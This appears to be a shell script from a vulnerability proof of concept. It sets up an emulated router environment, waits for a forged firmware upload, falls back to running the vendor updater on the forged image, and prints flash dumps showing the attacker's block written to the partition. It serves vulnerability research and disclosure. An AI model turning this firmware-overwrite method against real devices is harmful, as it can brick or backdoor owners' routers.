#!/bin/sh
# B08-22 PoC guest observer: brings up the emulated network and the flash back-end, waits until the vendor boot has
# started httpd, changes the admin password, then waits for the update chain and prints the evidence to the console.
# It never starts the update chain itself and never touches /tmp/fw_* (httpd/upgraded/ezpup/mtd do the work).
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
up() { cut -d' ' -f1 /proc/uptime; }
sleep 3
/lab/busd --insmod /lab/mii.ko
/lab/busd --insmod /lab/pcnet32.ko
sleep 2
ifconfig lo 127.0.0.1 up
ifconfig eth0 192.168.60.1 netmask 255.255.255.0 up

# flash partition "linux" (mtd4, 0xf90000 = 15936 KiB): empty back-end file, MEMERASE turns it into erased NOR flash
dd if=/dev/zero of=/lab/mtd/mtd4 bs=1024 count=0 seek=15936 2>/dev/null
echo "[b08] $(up)s network up; /proc/mtd as the vendor tools see it (mtdshim.so):"
cat /lab/proc_mtd

echo "[b08] $(up)s rcS state: sysstat='$(nvram get sysstat)' httpd pid(s) '$(pidof httpd)'; vendor processes (busybox ps, kernel threads hidden):"
ps | grep -v -E ' \[' | tr -s ' ' | cut -c1-100
# Emulator adaptation: rcS is stuck in R10dnsmasq in this VM (see README).  The update chain kills dnsmasq first
# (/sbin/stop_services.sh), rcS would then resume and R12httpd does "kill -9 httpd" before starting its own httpd -
# which would cut the request being tested.  httpd is started here with the init script's own command line instead.
rm -f /etc/rc.d/R12httpd
echo "[b08] nvram: platform=$(nvram get platform) prod_supercat=$(nvram get prod_supercat) prod_cat=$(nvram get prod_cat) prod_subcat=$(nvram get prod_subcat) fw_version=$(nvram get fw_version) model=$(nvram get model)"
echo "[b08] http_rule with the factory defaults : $(nvram get http_rule)   (^enable^remote^user^password^port)"
RULE="$(nvram get http_rule | awk -F^ -v OFS=^ '{$5="B08-PoC-Password-2026"; print}')"
nvram set http_rule="$RULE"; nvram commit
echo "[b08] http_rule after the admin password change: $(nvram get http_rule)"
kill $(pidof httpd) 2>/dev/null; sleep 1
cd /www && nice -n -20 /usr/sbin/httpd -p "$(nvram show http_rule 0 port)" -d /www >/dev/console 2>&1
sleep 3
echo "[b08] $(up)s httpd started (command line of etc/init.d/httpd, output -> console): pid(s) $(pidof httpd), listening: $(netstat -ltn | grep ':80 ' | tr -s ' ')"
echo '=== PROBE NOW ==='

# wait for one of the two files httpd's do_upgrade() polls
i=0
while [ $i -lt 100 ]; do
    [ -e /tmp/fw_correct ] && break
    [ -e /tmp/fw_incorrect ] && break
    sleep 1; i=$((i + 1))
done
sleep 25          # upgraded/httpd: sleep, then reboot() - intercepted by mtdshim.so
set -- $(ls -l /lab/fw_attack.bin); IMG=$5
echo "[b08] $(up)s after ${i}s: /tmp/fw_correct=$([ -e /tmp/fw_correct ] && echo present || echo absent) /tmp/fw_incorrect=$([ -e /tmp/fw_incorrect ] && echo present || echo absent) /tmp/mtd.verify='$(cat /tmp/mtd.verify 2>/dev/null)'"
echo "[b08] files left by the chain in /tmp: $(ls -l /tmp | grep -E 'ezp_firmware|fw_' | tr -s ' ' | tr '\n' ';')"
echo "[b08] upload file written by httpd: md5 $(md5sum /tmp/ezp_firmware_* 2>/dev/null | cut -c1-32)   POSTed file: md5 $(md5sum /lab/fw_attack.bin | cut -c1-32)"
if [ ! -e /tmp/fw_correct ] && [ ! -e /tmp/fw_incorrect ]; then
    echo "[b08] httpd did not hand the upload to upgraded -> running the vendor updater chain on the forged file by hand,"
    echo "[b08] exactly as httpd's _eval() does it (upgraded <file> -> ezpup -> mtd verify / mtd write):"
    rm -f /tmp/ezp_firmware_* /tmp/mtd.verify
    /usr/sbin/upgraded /lab/fw_attack.bin
    echo "[b08] upgraded exit code $?"
    sleep 5
    echo "[b08] after ${i}s+manual run: /tmp/fw_correct=$([ -e /tmp/fw_correct ] && echo present || echo absent) /tmp/fw_incorrect=$([ -e /tmp/fw_incorrect ] && echo present || echo absent) /tmp/mtd.verify='$(cat /tmp/mtd.verify 2>/dev/null)'"
fi
echo "[b08] processes still running: $(ps | grep -E 'httpd|upgraded|ezpup| mtd|stop_services' | tr -s ' ' | tr '\n' ';')"
echo '=== FLASH EVIDENCE BEGIN ==='
echo "[b08] forged update file: $IMG bytes (fih header 0x40 + attacker block); flash partition mtd4 AFTER the test:"
echo "[b08] bytes that differ from erased flash (0xFF): $(tr -d '\377' < /lab/mtd/mtd4 | wc -c)"
echo "[b08] md5 of the first $IMG bytes of the partition: $(dd if=/lab/mtd/mtd4 bs=1 count=$IMG 2>/dev/null | md5sum | cut -d' ' -f1)"
echo "[b08] partition offset 0x000: fih image header:"
dd if=/lab/mtd/mtd4 bs=64 count=1 2>/dev/null | hexdump -C
echo "[b08] partition offset 0x040: first attacker block:"
dd if=/lab/mtd/mtd4 bs=64 skip=1 count=3 2>/dev/null | hexdump -C
echo '=== FLASH EVIDENCE END ==='
